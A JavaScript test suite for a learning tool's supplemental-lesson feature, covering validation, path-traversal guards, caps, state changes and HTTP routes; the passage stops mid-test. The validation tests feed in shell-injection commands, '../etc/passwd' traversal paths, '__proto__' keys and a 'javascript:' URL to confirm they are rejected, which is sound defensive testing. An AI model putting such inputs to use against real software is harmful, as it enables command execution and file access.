/**
 * @fileoverview Tests for Local Agent Supplemental Lessons (`insert_lesson`):
 * strict validation, deterministic IDs & path-traversal guards, upsert & cap,
 * private learner storage & crash-safe WAL replay, Git auto-commit & sync
 * allowlist (with base course submodule strictly untouched), HTTP routes,
 * quiz grading, progress/exercise/ask on supplemental lessons, dismiss/restore,
 * and UI contract hooks.
 */

import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { createHash, randomUUID } from 'node:crypto';
import {
  existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { after, test } from 'node:test';
import { fileURLToPath } from 'node:url';

import { DevHost, Response } from '../lib/dev_host.mjs';
import { gitVersion } from '../lib/git_repo.mjs';
import { MAX_ACTIVE_SUPPLEMENTAL, validateProposal } from '../lib/inbox_reducer.mjs';
import { buildPreviewProposal, parseContext } from '../lib/preview_tutor.mjs';
import { POST_ROUTES, registerRoutes } from '../lib/routes.mjs';
import { LESSON_ID_RE } from '../lib/storage.mjs';
import { LearningStudio } from '../lib/studio.mjs';
import { Workspace } from '../lib/workspace.mjs';

const HERE = dirname(fileURLToPath(import.meta.url));
const SIDECAR = join(HERE, '..');
const FIXTURES = join(HERE, 'fixtures', 'curriculum');
const PUBLIC = join(SIDECAR, 'public');
const temps = [];
const closables = [];
const gitSkip = gitVersion() ? false : 'git is not installed';

function hashTree(dir) {
  const h = createHash('sha256');
  const walk = (d) => {
    for (const name of readdirSync(d, { withFileTypes: true }).sort((a, b) => a.name.localeCompare(b.name))) {
      const p = join(d, name.name);
      if (name.isDirectory()) walk(p);
      else h.update(name.name).update(readFileSync(p));
    }
  };
  walk(dir);
  return h.digest('hex');
}
const fixtureHash = hashTree(FIXTURES);

function tempDir(prefix) {
  const d = mkdtempSync(join(tmpdir(), prefix));
  temps.push(d);
  return d;
}

function boot({ dataRoot = tempDir('ls-sup-'), seriesId = 'default' } = {}) {
  const studio = new LearningStudio({ dataRoot, seriesId, curriculumDir: FIXTURES, mode: 'test' });
  closables.push(studio);
  return {
    studio,
    dataRoot,
    state: join(dataRoot, 'learner_repo', 'state', seriesId),
    overlays: join(dataRoot, 'learner_repo', 'overlays', seriesId),
    lessons: join(dataRoot, 'learner_repo', 'overlays', seriesId, 'lessons'),
    inbox: join(dataRoot, 'learner_repo', 'inbox'),
    local: join(dataRoot, 'local'),
  };
}

function bootGit({ dataRoot = tempDir('ls-sup-git-') } = {}) {
  const w = new Workspace({
    dataRoot, mode: 'test', useGit: true,
    bundle: { seriesId: 'fixture-series', curriculumDir: FIXTURES, mediaDir: null, labsDir: null },
  });
  closables.push(w);
  return { w, dataRoot, repo: join(dataRoot, 'learner_repo') };
}

after(() => {
  for (const c of closables) c.close();
  for (const d of temps) rmSync(d, { recursive: true, force: true });
  assert.equal(hashTree(FIXTURES), fixtureHash, 'base curriculum fixture must never change');
});

const git = (cwd, ...args) =>
  execFileSync('git', args, { cwd, encoding: 'utf8', env: { ...process.env, GIT_TERMINAL_PROMPT: '0' } }).trim();

const ask = (studio, text = 'What is a Jacobian?', extra = {}) =>
  studio.ask({ request_id: randomUUID(), lecture_id: 'L01', question_text: text, pin: { segment_id: 'L01.S03' }, ...extra });

const expectApi = (fn, status, code) => assert.throws(fn, (e) => {
  assert.equal(e.status, status, `expected status ${status} for ${code}, got ${e.status} (${e.code})`);
  assert.equal(e.code, code);
  return true;
});

function sampleLessonOp({ lecture_id = 'L04', position = 'before', concept_id = 'math.jacobian', title = 'Jacobian Foundations for Backprop' } = {}) {
  return {
    lecture_id,
    type: 'insert_lesson',
    anchor: { segment_id: null, position },
    payload: {
      title,
      subtitle: 'Dedicated bridge before hand-differentiating a Transformer',
      reason_md: `Build intuition for **${concept_id}** before ${lecture_id}.`,
      est_min: 20,
      concept_ids: [concept_id],
      objectives: ['Compute the m×n Jacobian matrix and contrast J·v with uᵀ·J.'],
      resources: [
        { resource_id: 'R.survey', title: 'Autodiff survey', url: 'https://arxiv.org/abs/1502.05767', kind: 'paper', authors: 'Baydin et al.', year: 2018 },
        { resource_id: 'R.notes', title: 'External notes', url: 'https://example.com/jacobian', kind: 'doc' },
      ],
      exercises: [
        {
          exercise_id: 'EX1',
          title: 'Build J via vjp rows',
          brief_md: 'Use `jax.vjp` to assemble the 2×2 Jacobian of `f(x, y) = [x*y, x+y]`.',
          est_min: 5,
          functions: ['jacobian_rows'],
          starter_file: 'scratch.py',
        },
      ],
      quizzes: [
        {
          quiz_id: 'Q1',
          band: 'remedial',
          type: 'mcq',
          prompt: 'If f: ℝ³ → ℝ², what is the shape of its Jacobian J?',
          choices: ['3 × 2', '2 × 3', '3 × 3', '2 × 2'],
          answer_index: 1,
          explanation: 'Rows index outputs (m = 2) and columns index inputs (n = 3).',
        },
        {
          quiz_id: 'Q2',
          band: 'remedial',
          type: 'numeric',
          prompt: 'For f(x, y) = [x·y, x + y] at (2, 3), what is ∂f₁/∂x?',
          answer: 3,
          tolerance: 0.01,
          explanation: '∂(x·y)/∂x = y = 3.',
        },
      ],
      segments: [
        { segment_id: 'S01', title: 'Rows and columns of J', kind: 'reading', start_min: 0, duration_min: 7, objective_indices: [0], content: { body_md: 'Entry Jᵢⱼ = ∂fᵢ/∂xⱼ.', resource_ids: ['R.notes'] } },
        { segment_id: 'S02', title: 'Survey note', kind: 'paper', start_min: 7, duration_min: 3, objective_indices: [0], content: { resource_id: 'R.survey', excerpt_md: 'Reverse mode computes gradients efficiently.', attribution: 'Baydin et al., 2018' } },
        { segment_id: 'S03', title: 'Hands-on pullback', kind: 'exercise', start_min: 10, duration_min: 5, objective_indices: [0], content: { exercise_id: 'EX1' } },
        { segment_id: 'S04', title: 'Quick check', kind: 'quiz', start_min: 15, duration_min: 5, objective_indices: [0], content: { quiz_ids: ['Q1', 'Q2'] } },
      ],
    },
  };
}

function lessonProposal(qid, overrides = {}) {
  return {
    schema_version: 1,
    question_id: qid,
    lecture_id: 'L01',
    decision: 'bridge',
    rationale: 'Dedicated bridge lesson before L04.',
    detected_concepts: [{ concept_id: 'math.jacobian', probe: 'definitional', confidence: 0.95 }],
    primary_concept_id: 'math.jacobian',
    answer_summary: 'Explained Jacobian matrix shape and VJP rows.',
    proposed_ops: [sampleLessonOp()],
    ...overrides,
  };
}

test('valid insert_lesson ingestion writes course.overlay.json and lessons/<id>.json without touching base', () => {
  const ctx = boot();
  const { studio } = ctx;
  const q = ask(studio);
  const prop = lessonProposal(q.question_id);
  writeFileSync(join(ctx.inbox, `${q.question_id}.json`), JSON.stringify(prop));
  const v = studio.stateVersion({ since: q.version });
  assert.ok(v.version > q.version);
  assert.ok(!existsSync(join(ctx.inbox, `${q.question_id}.json`)), 'consumed inbox file removed');
  assert.ok(v.changes.some((c) => c.summary.includes('supplemental lesson')), JSON.stringify(v.changes));

  const coPath = join(ctx.overlays, 'course.overlay.json');
  assert.ok(existsSync(coPath));
  const co = JSON.parse(readFileSync(coPath, 'utf8'));
  assert.equal(co.schema_version, 1);
  assert.equal(co.series_id, 'default');
  assert.equal(co.revision, 1);
  assert.equal(co.lessons.length, 1);
  const rec = co.lessons[0];
  assert.match(rec.lesson_id, LESSON_ID_RE);
  assert.match(rec.lesson_id, /^SUP-jacobian-foundations-for-backpro-[0-9a-f]{8}$/);
  assert.match(rec.op_id, /^OP-[0-9a-f]{10}$/);
  assert.equal(rec.anchor_lecture_id, 'L04');
  assert.equal(rec.position, 'before');
  assert.equal(rec.status, 'active');
  assert.equal(rec.est_min, 20);
  assert.deepEqual(rec.concept_ids, ['math.jacobian']);
  assert.equal(rec.origin.question_id, q.question_id);
  assert.equal(rec.origin.source_lecture_id, 'L01');
  assert.ok(rec.origin.gap_id);

  // Playable lesson JSON on disk.
  const lessonPath = join(ctx.lessons, `${rec.lesson_id}.json`);
  assert.ok(existsSync(lessonPath));
  const doc = JSON.parse(readFileSync(lessonPath, 'utf8'));
  assert.equal(doc.schema_version, 1);
  assert.equal(doc.lecture_id, rec.lesson_id);
  assert.equal(doc.kind, 'supplemental');
  assert.equal(doc.authoritative_base, false);
  assert.equal(doc.status, 'full');
  assert.equal(doc.anchor_lecture_id, 'L04');
  assert.equal(doc.position, 'before');
  assert.equal(doc.duration_min, 20);
  assert.equal(doc.expected_tier, 1);
  assert.deepEqual(doc.teaches, []);
  assert.deepEqual(doc.reviews, ['math.jacobian']);
  assert.deepEqual(doc.media, []);
  assert.equal(doc.segments.length, 4);
  assert.equal(doc.segments[0].segment_id, `${rec.lesson_id}.S01`);
  assert.equal(doc.quizzes[0].segment_id, `${rec.lesson_id}.S04`);
  assert.equal(doc.resources[0].verified, true, 'known curriculum URL marked verified');
  assert.equal(doc.resources[1].verified, false, 'external URL marked unverified');

  // Does NOT count against L04's +30 min inline overlay cap.
  assert.equal(studio.lecture({ lecture_id: 'L04' }).added_min, 0);
  // Base roadmap never renumbered or altered.
  const course = studio.course();
  assert.deepEqual(course.roadmap.map((l) => l.lecture_id), ['L01', 'L02', 'L03', 'L04', 'L05']);
  assert.equal(course.supplemental_lessons.length, 1);
  assert.equal(course.supplemental_lessons[0].lesson_id, rec.lesson_id);
  assert.equal('slot' in course.supplemental_lessons[0], false, 'internal slot omitted from API');

  // Journal recorded supplemental_lesson_added.
  const events = studio.gaps({}).journal.filter((e) => e.type === 'supplemental_lesson_added');
  assert.equal(events.length, 1);
  assert.equal(events[0].lesson_id, rec.lesson_id);
});

function addLesson(studio, op = sampleLessonOp()) {
  const q = ask(studio);
  studio.overlayMutate({ action: 'import', proposal: lessonProposal(q.question_id, { proposed_ops: [op] }) });
  return studio.course().supplemental_lessons[0].lesson_id;
}

test('same ids, new revision: reset only changed activities and reject stale grading', () => {
  const { studio } = boot();
  const id = addLesson(studio);
  const lecture = () => studio.lecture({ lecture_id: id });
  assert.equal(lecture().base.content_rev, 1);
  const answer = { attempt_id: randomUUID(), lecture_id: id, quiz_id: 'Q1', answer_index: 1, content_rev: 1 };
  assert.equal(studio.quizSubmit(answer).correct, true);
  studio.quizSubmit({ lecture_id: id, quiz_id: 'Q2', attempt_id: randomUUID(), answer: 3 });
  studio.exerciseUpdate({ lecture_id: id, exercise_id: 'EX1', status: 'self_reported_done' });
  for (const seg of ['S01', 'S02', 'S04']) {
    studio.progressUpdate({ lecture_id: id, segment_id: `${id}.${seg}`, done: true });
  }
  const op = sampleLessonOp();
  op.payload.quizzes[0].answer_index = 2;
  op.payload.exercises[0].brief_md = 'New implementation task';
  op.payload.segments[0].content.body_md = 'Revised reading';
  assert.equal(addLesson(studio, op), id);
  const updated = lecture();
  assert.equal(updated.base.content_rev, 2);
  assert.equal(updated.quiz_results.Q1, undefined);
  assert.equal(updated.quiz_results.Q2.correct, true);
  assert.equal(updated.exercise_status.EX1, undefined);
  assert.deepEqual(updated.segments_done, [`${id}.S02`]);
  expectApi(() => studio.quizSubmit({ ...answer, attempt_id: randomUUID() }), 409, 'stale_question');
  expectApi(() => studio.quizSubmit({ ...answer, content_rev: 2 }), 409, 'stale_question');
  const fresh = studio.quizSubmit({ ...answer, attempt_id: randomUUID(), content_rev: 2, answer_index: 2 });
  assert.deepEqual([fresh.correct, fresh.counted, fresh.attempts], [true, true, 1]);
});

test('complete, undo, restore and dismiss keep progress and write permissions consistent', () => {
  const { studio } = boot();
  const id = addLesson(studio);
  const mutate = (action) => studio.overlayMutate({ action, lesson_id: id, expected_version: studio.stateVersion({}).version });
  const status = () => {
    const c = studio.course();
    return [c.supplemental_lessons[0].status, c.learner_state.lecture_progress[id].status];
  };
  mutate('complete');
  assert.deepEqual(status(), ['completed', 'completed']);
  const step = { lecture_id: id, segment_id: `${id}.S02` };
  studio.progressUpdate({ ...step, done: false });
  assert.deepEqual(status(), ['active', 'in_progress']);
  studio.progressUpdate({ ...step, done: true });
  assert.deepEqual(status(), ['completed', 'completed']);
  mutate('restore');
  assert.deepEqual(status(), ['active', 'in_progress']);
  mutate('complete');
  mutate('dismiss');
  expectApi(() => studio.progressUpdate(step), 409, 'lesson_dismissed');
  expectApi(() => studio.exerciseUpdate({ lecture_id: id, exercise_id: 'EX1', status: 'in_progress' }), 409, 'lesson_dismissed');
  expectApi(() => studio.quizSubmit({ lecture_id: id, quiz_id: 'Q1', answer_index: 1, attempt_id: randomUUID() }), 409, 'lesson_dismissed');
  mutate('restore');
  assert.deepEqual(status(), ['active', 'in_progress']);
});

test('supplemental pins use their own teaching tier but proposals target the base anchor', () => {
  const { studio } = boot();
  const id = addLesson(studio);
  const before = studio.course().learner_state.concept_mastery['math.jacobian'].evidence_count;
  const q = ask(studio, 'What is a Jacobian?', { lecture_id: id, pin: { segment_id: `${id}.S01` } });
  const ctx = parseContext(q.prompt);
  assert.deepEqual([ctx.lecture_tier, ctx.local_analysis.relation, q.local.severity], [1, 'taught', 'on_level']);
  assert.equal(ctx.upcoming.find((u) => u.is_anchor).lecture_id, 'L04');
  assert.equal(ctx.lecture_concepts.find((c) => c.concept_id === 'math.jacobian').relation, 'taught');
  const proposal = buildPreviewProposal(ctx, studio.curriculum);
  assert.equal(proposal.lecture_id, id);
  assert.equal(proposal.proposed_ops[0].lecture_id, 'L04');
  assert.deepEqual(proposal.proposed_ops[0].anchor, { segment_id: null, position: 'end' });
  studio.overlayMutate({ action: 'import', proposal });
  const audit = studio.gaps({ lecture_id: id }).audit[0];
  assert.deepEqual([audit.t_lec, audit.relation, audit.severity], [1, 'taught', 'on_level']);
  assert.equal(studio.course().learner_state.concept_mastery['math.jacobian'].evidence_count, before);
});

test('missing and corrupt lesson files are isolated, restorable on disk, and dismissible', () => {
  const { studio, lessons } = boot();
  const id = addLesson(studio);
  const file = join(lessons, `${id}.json`);
  const saved = readFileSync(file);
  rmSync(file);
  for (const content of [null, '{', '{}']) {
    if (content) writeFileSync(file, content);
    assert.deepEqual(studio.unavailableLessons(), [id]);
    assert.equal(studio.course().supplemental_lessons[0].status, 'unavailable');
    expectApi(() => studio.lecture({ lecture_id: id }), 404, 'lesson_unavailable');
    expectApi(() => ask(studio, 'What is this?', { lecture_id: id, pin: {} }), 404, 'lesson_unavailable');
    assert.ok(ask(studio).question_id);
  }
  writeFileSync(file, saved);
  assert.equal(studio.lecture({ lecture_id: id }).supplemental_status, 'active');
  rmSync(file);
  studio.overlayMutate({ action: 'dismiss', lesson_id: id, expected_version: studio.stateVersion({}).version });
  assert.equal(studio.course().supplemental_lessons[0].status, 'dismissed');
});

test('strict validation rejects invalid insert_lesson proposals whole', () => {
  const ctx = boot();
  const { studio } = ctx;
  const q = ask(studio, 'What is a Jacobian?', { lecture_id: 'L02', pin: { segment_id: null } });
  const good = lessonProposal(q.question_id, { lecture_id: 'L02' });
  const mutate = (fn) => { const p = structuredClone(good); fn(p); return p; };
  const cases = [
    ...['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty'].flatMap((id) => [
      [mutate((p) => { p.proposed_ops[0].payload.quizzes[0].quiz_id = id; }), 'bad_quiz_id'],
      [mutate((p) => { p.proposed_ops[0].payload.exercises[0].exercise_id = id; }), 'bad_exercise_id'],
    ]),
    ...['python -m pytest test.py; echo x', 'echo x | sh', 'python -m pytest $(pwd)', 'python -m pytest a b'].map((cmd) =>
      [mutate((p) => { p.proposed_ops[0].payload.exercises[0].test_command = cmd; }), 'bad_test_command']),
    [mutate((p) => { p.proposed_ops[0].lecture_id = 'L42'; }), 'unknown_lecture'],
    [mutate((p) => { p.proposed_ops[0].lecture_id = '../L02'; }), 'unknown_lecture'],
    [mutate((p) => { p.proposed_ops[0].lecture_id = 'SUP-foo-12345678'; }), 'unknown_lecture'],
    [mutate((p) => { p.proposed_ops[0].lecture_id = 'L01'; }), 'lecture_not_eligible'],
    [mutate((p) => { p.proposed_ops[0].anchor.position = 'start'; }), 'bad_position'],
    [mutate((p) => { p.proposed_ops[0].anchor.position = 'end'; }), 'bad_position'],
    [mutate((p) => { p.proposed_ops[0].anchor.segment_id = 'L01.S01'; }), 'segment_not_allowed'],
    [mutate((p) => { p.proposed_ops[0].payload.lesson_id = 'SUP-../evil'; }), 'unknown_key'],
    [mutate((p) => { p.proposed_ops[0].payload.expected_tier = 5; }), 'unknown_key'],
    [mutate((p) => { p.proposed_ops[0].payload.status = 'completed'; }), 'unknown_key'],
    [mutate((p) => { p.proposed_ops[0].payload.media = []; }), 'unknown_key'],
    [mutate((p) => { p.proposed_ops[0].payload.authoritative_base = true; }), 'unknown_key'],
    [mutate((p) => { p.proposed_ops[0].payload.est_min = 4; }), 'bad_est_min'],
    [mutate((p) => { p.proposed_ops[0].payload.est_min = 61; }), 'bad_est_min'],
    [mutate((p) => { p.proposed_ops[0].est_min = 15; }), 'bad_est_min'],
    [mutate((p) => { p.proposed_ops[0].payload.concept_ids = []; }), 'bad_concept_ids'],
    [mutate((p) => { p.proposed_ops[0].payload.concept_ids = ['math.made_up']; }), 'unknown_concept'],
    [mutate((p) => { p.proposed_ops[0].payload.concept_ids = ['math.chain_rule']; }), 'concept_not_detected'],
    [mutate((p) => { p.proposed_ops[0].payload.concept_ids = ['math.jacobian', 'math.jacobian']; }), 'duplicate_concept'],
    [mutate((p) => { p.proposed_ops[0].payload.resources[0].url = 'http://insecure.example/'; }), 'bad_url'],
    [mutate((p) => { p.proposed_ops[0].payload.resources[0].url = 'javascript:alert(1)'; }), 'bad_url'],
    [mutate((p) => { p.proposed_ops[0].payload.resources[0].resource_id = '../evil'; }), 'bad_resource_id'],
    [mutate((p) => { p.proposed_ops[0].payload.exercises[0].exercise_id = '../ex'; }), 'bad_exercise_id'],
    [mutate((p) => { p.proposed_ops[0].payload.exercises[0].starter_file = '../etc/passwd'; }), 'bad_starter_file'],
    [mutate((p) => { p.proposed_ops[0].payload.quizzes[0].quiz_id = 'a/b'; }), 'bad_quiz_id'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[0].segment_id = '../s01'; }), 'bad_segment_id'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[0].kind = 'video'; }), 'bad_segment_kind'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[0].start_min = 1; }), 'non_contiguous_segments'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[1].start_min = 8; }), 'non_contiguous_segments'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[0].duration_min = 8; p.proposed_ops[0].payload.segments[1].start_min = 8; p.proposed_ops[0].payload.segments[2].start_min = 11; p.proposed_ops[0].payload.segments[3].start_min = 16; }), 'duration_mismatch'],
    [mutate((p) => { p.proposed_ops[0].payload.segments = []; }), 'bad_segments'],
    [mutate((p) => {
      p.proposed_ops[0].payload.est_min = 9;
      p.proposed_ops[0].payload.segments = Array.from({ length: 9 }, (_, i) => ({
        segment_id: `S${i}`, title: `T${i}`, kind: 'reading', start_min: i, duration_min: 1, content: { body_md: 'x' },
      }));
    }), 'bad_segments'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[0].content.resource_ids = ['NOPE']; }), 'unknown_resource'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[2].content.exercise_id = 'NOPE'; }), 'unknown_exercise'],
    [mutate((p) => { p.proposed_ops[0].payload.segments[3].content.quiz_ids = ['NOPE']; }), 'unknown_quiz'],
    [mutate((p) => { p.proposed_ops.push(sampleLessonOp({ title: 'Duplicate' })); }), 'too_many_ops_of_type'],
  ];
  for (const [prop, code] of cases) {
    assert.throws(
      () => studio.overlayMutate({ action: 'import', proposal: prop }),
      (e) => e.status === 400 && e.code === 'invalid_proposal' && e.extra.errors.some((x) => x.code === code),
      `expected ${code}`
    );
  }
  assert.equal(studio.course().supplemental_lessons.length, 0);
  assert.ok(!existsSync(join(ctx.overlays, 'course.overlay.json')));

  // Wrapper est_min matching payload.est_min is accepted.
  const withEst = mutate((p) => {
    p.proposed_ops[0].est_min = 20;
    p.proposed_ops[0].payload.exercises[0].test_command = 'LAB_STARTER=1 python3 -m pytest lab_test.py::TestRows';
  });
  assert.equal(validateProposal(withEst, { question: { question_id: q.question_id, lecture_id: 'L02' }, cur: studio.curriculum }).ok, true);
});

test('path-traversal and malformed SUP- IDs are rejected across API endpoints', () => {
  const { studio } = boot();
  const v = studio.stateVersion({}).version;
  for (const bad of ['SUP-../etc/passwd', 'SUP-a/b-12345678', 'SUP-UPPER-12345678', 'SUP-short', 'SUP-..']) {
    expectApi(() => studio.lecture({ lecture_id: bad }), 400, 'invalid_lesson_id');
    expectApi(() => studio.progressUpdate({ lecture_id: bad, segment_id: null }), 400, 'invalid_lesson_id');
    expectApi(() => studio.quizSubmit({ attempt_id: randomUUID(), lecture_id: bad, quiz_id: 'Q1', answer_index: 0 }), 400, 'invalid_lesson_id');
    expectApi(() => studio.exerciseUpdate({ lecture_id: bad, exercise_id: 'EX1', status: 'in_progress' }), 400, 'invalid_lesson_id');
    expectApi(() => studio.ask({ request_id: randomUUID(), lecture_id: bad, question_text: 'hi', pin: { segment_id: null } }), 400, 'invalid_lesson_id');
    expectApi(() => studio.gaps({ lecture_id: bad }), 400, 'invalid_lesson_id');
    expectApi(() => studio.overlayMutate({ action: 'dismiss', lesson_id: bad, expected_version: v }), 400, 'invalid_lesson_id');
  }
  expectApi(() => studio.lecture({ lecture_id: 'SUP-missing-00000000' }), 404, 'unknown_lecture');
  expectApi(() => studio.overlayMutate({ action: 'dismiss', lesson_id: 'SUP-missing-00000000', expected_version: v }), 404, 'unknown_lesson');
});

test('policy gating skips insert_lesson on on_level/no_gap and allows gap severities and stretch', () => {
  const { studio } = boot();
  const q1 = ask(studio, 'What is a Jacobian?');
  studio.overlayMutate({
    action: 'import',
    proposal: lessonProposal(q1.question_id, { decision: 'no_gap' }),
  });
  assert.equal(studio.course().supplemental_lessons.length, 0);
  const row1 = studio.gaps({}).audit.find((r) => r.question_id === q1.question_id);
  assert.ok(row1.skipped.some((s) => s.type === 'insert_lesson' && s.reason === 'not_allowed_for_on_level'));

  const q2 = ask(studio, 'What is FlashAttention?');
  studio.overlayMutate({
    action: 'import',
    proposal: {
      schema_version: 1,
      question_id: q2.question_id,
      decision: 'stretch',
      rationale: 'Optional preview lesson.',
      detected_concepts: [{ concept_id: 'sys.flash_attention', probe: 'definitional', confidence: 0.9 }],
      primary_concept_id: 'sys.flash_attention',
      proposed_ops: [sampleLessonOp({ lecture_id: 'L05', position: 'after', concept_id: 'sys.flash_attention', title: 'FlashAttention Deep Dive' })],
    },
  });
  assert.equal(studio.course().supplemental_lessons.length, 1);
});

test('upsert updates active (anchor, primary_concept) in place and preserves dismissed/completed', () => {
  const ctx = boot();
  const { studio } = ctx;
  const q1 = ask(studio);
  studio.overlayMutate({ action: 'import', proposal: lessonProposal(q1.question_id) });
  const first = studio.course().supplemental_lessons[0];

  // Second question proposes a revised lesson for the same (L04, math.jacobian).
  const q2 = ask(studio, 'Can you explain the Jacobian again?');
  studio.overlayMutate({
    action: 'import',
    proposal: lessonProposal(q2.question_id, {
      proposed_ops: [sampleLessonOp({ lecture_id: 'L04', position: 'after', title: 'Jacobian Revised Edition' })],
    }),
  });
  const list = studio.course().supplemental_lessons;
  assert.equal(list.length, 1, 'upserted in place, no duplicate');
  assert.equal(list[0].lesson_id, first.lesson_id, 'lesson_id reused');
  assert.equal(list[0].op_id, first.op_id, 'op_id reused');
  assert.equal(list[0].title, 'Jacobian Revised Edition');
  assert.equal(list[0].position, 'after');
  assert.equal(readdirSync(ctx.lessons).length, 1, 'no orphaned lesson file left behind');
  assert.ok(studio.gaps({}).journal.some((e) => e.type === 'supplemental_lesson_updated'));

  // Dismiss it, then propose again: dismissed learner decision is preserved.
  const v = studio.stateVersion({}).version;
  studio.overlayMutate({ action: 'dismiss', lesson_id: first.lesson_id, expected_version: v });
  const q3 = ask(studio, 'Jacobian one more time');
  studio.overlayMutate({
    action: 'import',
    proposal: lessonProposal(q3.question_id, {
      proposed_ops: [sampleLessonOp({ lecture_id: 'L04', title: 'Should Not Overwrite' })],
    }),
  });
  const after = studio.course().supplemental_lessons[0];
  assert.equal(after.status, 'dismissed');
  assert.equal(after.title, 'Jacobian Revised Edition');
});

test(`active supplemental cap is ${MAX_ACTIVE_SUPPLEMENTAL}; 13th is skipped and restore rejects when full`, () => {
  const { studio } = boot();
  const concepts = ['math.jacobian', 'math.gradient', 'math.chain_rule'];
  const anchors = ['L01', 'L02', 'L03', 'L04', 'L05'];
  const pairs = [];
  for (const c of concepts) for (const a of anchors) pairs.push([c, a]);

  for (let i = 0; i < MAX_ACTIVE_SUPPLEMENTAL; i++) {
    const [cid, anchor] = pairs[i];
    const q = ask(studio, `What is ${cid}? #${i}`);
    studio.overlayMutate({
      action: 'import',
      proposal: {
        schema_version: 1,
        question_id: q.question_id,
        decision: 'bridge',
        detected_concepts: [{ concept_id: cid, probe: 'definitional', confidence: 0.9 }],
        primary_concept_id: cid,
        proposed_ops: [sampleLessonOp({ lecture_id: anchor, concept_id: cid, title: `Bridge ${i}` })],
      },
    });
  }
  assert.equal(studio.course().supplemental_lessons.filter((l) => l.status === 'active').length, MAX_ACTIVE_SUPPLEMENTAL);

  // 13th distinct slot is skipped explicitly.
  const [cid13, anchor13] = pairs[12];
  const q13 = ask(studio, 'What about a 13th?');
  studio.overlayMutate({
    action: 'import',
    proposal: {
      schema_version: 1,
      question_id: q13.question_id,
      decision: 'bridge',
      detected_concepts: [{ concept_id: cid13, probe: 'definitional', confidence: 0.9 }],
      primary_concept_id: cid13,
      proposed_ops: [sampleLessonOp({ lecture_id: anchor13, concept_id: cid13, title: 'Bridge 12' })],
    },
  });
  assert.equal(studio.course().supplemental_lessons.length, MAX_ACTIVE_SUPPLEMENTAL);
  const row13 = studio.gaps({}).audit.find((r) => r.question_id === q13.question_id);
  assert.ok(row13.skipped.some((s) => s.reason === 'supplemental_cap_reached'));

  // Complete one, add the 13th, then try to reopen it by undo or restore.
  const victim = studio.course().supplemental_lessons[0];
  let v = studio.stateVersion({}).version;
  studio.overlayMutate({ action: 'complete', lesson_id: victim.lesson_id, expected_version: v });
  const q14 = ask(studio, 'Now room for 13th');
  studio.overlayMutate({
    action: 'import',
    proposal: {
      schema_version: 1,
      question_id: q14.question_id,
      decision: 'bridge',
      detected_concepts: [{ concept_id: cid13, probe: 'definitional', confidence: 0.9 }],
      primary_concept_id: cid13,
      proposed_ops: [sampleLessonOp({ lecture_id: anchor13, concept_id: cid13, title: 'Bridge 13' })],
    },
  });
  assert.equal(studio.course().supplemental_lessons.filter((l) => l.status === 'active').length, MAX_ACTIVE_SUPPLEMENTAL);
  v = studio.stateVersion({}).version;
  const undo = { lecture_id: victim.lesson_id, segment_id: `${victim.lesson_id}.S01`, done: false };
  expectApi(() => studio.progressUpdate(undo), 409, 'supplemental_cap_reached');
  assert.equal(studio.course().learner_state.lecture_progress[victim.lesson_id].status, 'completed');
  expectApi(() => studio.overlayMutate({ action: 'restore', lesson_id: victim.lesson_id, expected_version: v }), 409, 'supplemental_cap_reached');
  studio.overlayMutate({ action: 'dismiss', lesson_id: victim.lesson_id, expected_version: v });
  v = studio.stateVersion({}).version;
  expectApi(() => studio.overlayMutate({ action: 'restore', lesson_id: victim.lesson_id, expected_version: v }), 409, 'supplemental_cap_reached');
});

test('HTTP /api/course, /api/lecture, quiz grading, progress auto-complete, exercise, ask, dismiss & restore', async () => {
  const { studio } = boot();
  const token = 'test-token-0123456789abcdef';
  const host = new DevHost({ token, port: 0, host: '127.0.0.1' });
  registerRoutes(host, { studio: () => studio }, { Response, publicDir: PUBLIC });
  await host.run();
  closables.push({ close: () => host.close() });
  const post = async (path, body) => {
    const res = await fetch(`http://127.0.0.1:${host.port}${path}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-sidecar-token': token },
      body: JSON.stringify(body || {}),
    });
    return { status: res.status, body: await res.json() };
  };

  assert.ok(POST_ROUTES.includes('/api/course') && POST_ROUTES.includes('/api/lecture'));
  const q = ask(studio);
  studio.overlayMutate({ action: 'import', proposal: lessonProposal(q.question_id) });

  const cRes = await post('/api/course', {});
  assert.equal(cRes.status, 200);
  const sup = cRes.body.supplemental_lessons[0];
  assert.ok(sup);

  // /api/lecture loads supplemental lesson and strips all answer keys.
  const lRes = await post('/api/lecture', { lecture_id: sup.lesson_id });
  assert.equal(lRes.status, 200);
  assert.equal(lRes.body.is_supplemental, true);
  assert.equal(lRes.body.anchor_lecture_id, 'L04');
  assert.equal(lRes.body.position, 'before');
  assert.equal(lRes.body.base.authoritative_base, false);
  const rawJson = JSON.stringify(lRes.body);
  assert.ok(!rawJson.includes('answer_index'), 'answer_index must be stripped');
  assert.ok(!rawJson.includes('"answer"'), 'numeric answer must be stripped');

  // Quiz submission: wrong then right MCQ, idempotent replay, numeric within tolerance, reject op_id.
  const badAttempt = randomUUID();
  const wrong = await post('/api/quiz/submit', { attempt_id: badAttempt, lecture_id: sup.lesson_id, quiz_id: 'Q1', answer_index: 0 });
  assert.deepEqual([wrong.status, wrong.body.correct, wrong.body.correct_index], [200, false, 1]);
  const replay = await post('/api/quiz/submit', { attempt_id: badAttempt, lecture_id: sup.lesson_id, quiz_id: 'Q1', answer_index: 0 });
  assert.equal(replay.body.replayed, true);
  const right = await post('/api/quiz/submit', { attempt_id: randomUUID(), lecture_id: sup.lesson_id, quiz_id: 'Q1', answer_index: 1 });
  assert.deepEqual([right.status, right.body.correct, right.body.attempts], [200, true, 2]);
  const numOk = await post('/api/quiz/submit', { attempt_id: randomUUID(), lecture_id: sup.lesson_id, quiz_id: 'Q2', answer: 3.005 });
  assert.deepEqual([numOk.status, numOk.body.correct], [200, true]);
  const withOp = await post('/api/quiz/submit', { attempt_id: randomUUID(), lecture_id: sup.lesson_id, quiz_id: 'Q1', op_id: 'OP-0123456789', answer_index: 1 });
